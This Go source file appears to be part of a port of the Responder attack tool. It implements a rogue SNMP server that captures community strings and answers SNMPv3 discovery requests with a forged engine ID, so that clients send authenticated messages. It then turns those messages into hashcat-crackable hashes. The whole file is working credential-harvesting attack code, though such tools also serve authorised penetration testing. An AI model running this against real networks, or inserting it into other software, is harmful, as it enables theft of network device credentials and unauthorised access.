package server

import (
	"bytes"
	"encoding/hex"
	"fmt"
	"net"

	"go-responder/internal/core"
)

// ServeSNMP listens on UDP 161 for SNMPv1/v2c/v3 requests and captures
// community strings (v1/v2c) or USM auth parameters (v3), building a
// hashcat-crackable hash for SNMPv3.
func ServeSNMP(ifaceIP net.IP) {
	addr := fmt.Sprintf("%s:161", ifaceIP)
	conn, err := net.ListenPacket("udp4", addr)
	if err != nil {
		core.LogError("SNMP listen %s - %v (need root?)", addr, err)
		return
	}
	core.LogInfo("SNMP listening on %s:161", ifaceIP)
	buf := make([]byte, 4096)
	for {
		n, src, err := conn.ReadFrom(buf)
		if err != nil {
			continue
		}
		pkt := make([]byte, n)
		copy(pkt, buf[:n])
		go func(pkt []byte, src net.Addr) {
			if resp := HandleSNMPPacket(pkt, src); resp != nil {
				conn.WriteTo(resp, src)
			}
		}(pkt, src)
	}
}

// ── minimal BER/DER TLV codec (just enough for SNMP) ───────────────────────

type berElem struct {
	tag  byte
	data []byte
}

// berReadTLV reads one tag-length-value from data and returns the remainder.
func berReadTLV(data []byte) (tag byte, value, rest []byte, ok bool) {
	if len(data) < 2 {
		return 0, nil, nil, false
	}
	tag = data[0]
	lenByte := data[1]
	data = data[2:]
	var l int
	if lenByte&0x80 == 0 {
		l = int(lenByte)
	} else {
		n := int(lenByte & 0x7f)
		if n == 0 || n > 4 || len(data) < n {
			return 0, nil, nil, false
		}
		for i := 0; i < n; i++ {
			l = l<<8 | int(data[i])
		}
		data = data[n:]
	}
	if l < 0 || len(data) < l {
		return 0, nil, nil, false
	}
	return tag, data[:l], data[l:], true
}

// berParseAll splits data into a flat sequence of top-level TLVs.
func berParseAll(data []byte) []berElem {
	var out []berElem
	for len(data) > 0 {
		tag, val, rest, ok := berReadTLV(data)
		if !ok {
			break
		}
		out = append(out, berElem{tag, val})
		data = rest
	}
	return out
}

func berLen(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	var b []byte
	for n > 0 {
		b = append([]byte{byte(n & 0xff)}, b...)
		n >>= 8
	}
	return append([]byte{byte(0x80 | len(b))}, b...)
}

func berTLV(tag byte, content []byte) []byte {
	out := []byte{tag}
	out = append(out, berLen(len(content))...)
	return append(out, content...)
}

func berSeq(elems ...[]byte) []byte {
	var content []byte
	for _, e := range elems {
		content = append(content, e...)
	}
	return berTLV(0x30, content)
}

func berInt(v int64) []byte {
	if v == 0 {
		return berTLV(0x02, []byte{0})
	}
	var b []byte
	for v > 0 {
		b = append([]byte{byte(v & 0xff)}, b...)
		v >>= 8
	}
	if b[0]&0x80 != 0 {
		b = append([]byte{0}, b...)
	}
	return berTLV(0x02, b)
}

func berOctet(data []byte) []byte {
	return berTLV(0x04, data)
}

// ── SNMP message handling ───────────────────────────────────────────────────

// snmpAuthByLen guesses the USM auth algorithm/hashcat mode from the
// auth-parameters length, mirroring Responder's SNMP.py heuristic.
func snmpAuthByLen(n int) (name string, mode int, authType int) {
	switch n {
	case 12:
		return "HMAC-MD5-96/HMAC-SHA1-96", 25000, 0
	case 16:
		return "HMAC-SHA224", 25300, 2
	case 24:
		return "HMAC-SHA256", 25400, 3
	case 32:
		return "HMAC-SHA384", 25500, 4
	case 48:
		return "HMAC-SHA512", 25600, 5
	default:
		return "", 0, 0
	}
}

// HandleSNMPPacket parses one SNMP datagram and captures credentials.
// It returns an optional reply (used only for the SNMPv3 engine-discovery
// handshake, to coax the client into sending its real auth parameters).
func HandleSNMPPacket(pkt []byte, src net.Addr) []byte {
	_, body, _, ok := berReadTLV(pkt)
	if !ok {
		return nil
	}
	top := berParseAll(body)
	if len(top) < 2 || top[0].tag != 0x02 {
		return nil
	}
	version := berToInt(top[0].data)

	if version == 3 {
		return handleSNMPv3(pkt, top, src)
	}
	return handleSNMPv1v2c(top, version, src)
}

func berToInt(data []byte) int64 {
	var v int64
	for _, b := range data {
		v = v<<8 | int64(b)
	}
	return v
}

func handleSNMPv1v2c(top []berElem, version int64, src net.Addr) []byte {
	if len(top) < 2 || top[1].tag != 0x04 {
		return nil
	}
	community := string(top[1].data)
	if community == "" || !isPrintableASCII(community) {
		return nil
	}
	ver := "v1"
	if version == 1 {
		ver = "v2c"
	}
	core.LogVerbose("SNMP %s community string from %s: %s", ver, src, community)
	core.SaveCleartext("SNMP-"+ver, src.String(), community, "", community)
	return nil
}

func handleSNMPv3(pkt []byte, top []berElem, src net.Addr) []byte {
	if len(top) < 3 || top[2].tag != 0x04 {
		return nil
	}
	// top[2].data is an OCTET STRING whose *value* is itself a BER-encoded
	// SEQUENCE (UsmSecurityParameters) - unwrap that SEQUENCE before reading
	// its 6 fields.
	seqTag, seqBody, _, ok := berReadTLV(top[2].data)
	if !ok || seqTag != 0x30 {
		return nil
	}
	usm := berParseAll(seqBody)
	// USM SEQUENCE: engineID, engineBoots, engineTime, userName, authParams, privParams
	if len(usm) < 6 {
		return nil
	}
	engineID := usm[0].data
	userName := string(usm[3].data)
	authParams := usm[4].data

	allZero := true
	for _, b := range authParams {
		if b != 0 {
			allZero = false
			break
		}
	}

	if len(engineID) == 0 && userName == "" {
		// Engine discovery (bootstrap) request - reply with a fresh engine ID
		// so the client follows up with its real credentials.
		return buildSNMPv3DiscoveryResponse(top)
	}

	if len(authParams) == 0 || allZero {
		if userName != "" {
			core.LogVerbose("SNMPv3 noAuth user from %s: %s", src, userName)
			core.SaveCleartext("SNMP-v3-noAuth", src.String(), userName, "", "(noAuth)")
		}
		return nil
	}

	name, mode, authType := snmpAuthByLen(len(authParams))
	// Hashcat recomputes the HMAC over the packet with auth params zeroed out.
	zeroed := bytes.Replace(pkt, authParams, make([]byte, len(authParams)), 1)
	packetHex := hex.EncodeToString(zeroed)
	engineHex := hex.EncodeToString(engineID)
	authHex := hex.EncodeToString(authParams)

	var hash string
	if mode != 0 {
		hash = fmt.Sprintf("$SNMPv3$%d$1$%s$%s$%s", authType, packetHex, engineHex, authHex)
		core.LogVerbose("SNMPv3 %s auth from %s (user=%s) -> hashcat -m %d", name, src, userName, mode)
	} else {
		hash = fmt.Sprintf("%s:%s:%s", userName, packetHex, authHex)
	}
	core.SaveCapture("SNMP-v3", src.String(), userName, "", "SNMPv3", hash)
	return nil
}

// buildSNMPv3DiscoveryResponse builds a minimal SNMPv3 Report message
// carrying a freshly generated engine ID, so the client proceeds to send
// its authenticated request (which we then capture in handleSNMPv3).
func buildSNMPv3DiscoveryResponse(top []berElem) []byte {
	if len(top) < 2 {
		return nil
	}
	globalData := berParseAll(top[1].data)
	msgID := int64(0)
	if len(globalData) > 0 {
		msgID = berToInt(globalData[0].data)
	}

	engineID := append([]byte{0x80, 0x00, 0x00, 0x00, 0x05}, core.GlobalChallenge[:]...)
	engineID = append(engineID, 0, 0, 0, 0)
	engineID = engineID[:17]

	usm := berSeq(
		berOctet(engineID),
		berInt(1), // engine boots
		berInt(1), // engine time
		berOctet(nil),
		berOctet(make([]byte, 12)),
		berOctet(nil),
	)

	varbind := berSeq(
		berTLV(0x06, []byte{0x2b, 0x06, 0x01, 0x06, 0x03, 0x0f, 0x01, 0x01, 0x04, 0x00}),
		berInt(1),
	)
	varbindList := berSeq(varbind)
	reportPDU := berTLV(0xa8, concat(berInt(msgID), berInt(0), berInt(0), varbindList))

	scopedPDU := berSeq(berOctet(engineID), berOctet(nil), reportPDU)

	flags := []byte{0x04}
	msg := berSeq(
		berInt(3),
		berSeq(berInt(msgID), berInt(65507), berOctet(flags), berInt(3)),
		berOctet(usm),
		scopedPDU,
	)
	return msg
}

func concat(parts ...[]byte) []byte {
	var out []byte
	for _, p := range parts {
		out = append(out, p...)
	}
	return out
}

func isPrintableASCII(s string) bool {
	for _, c := range s {
		if c < 32 || c > 126 {
			return false
		}
	}
	return true
}
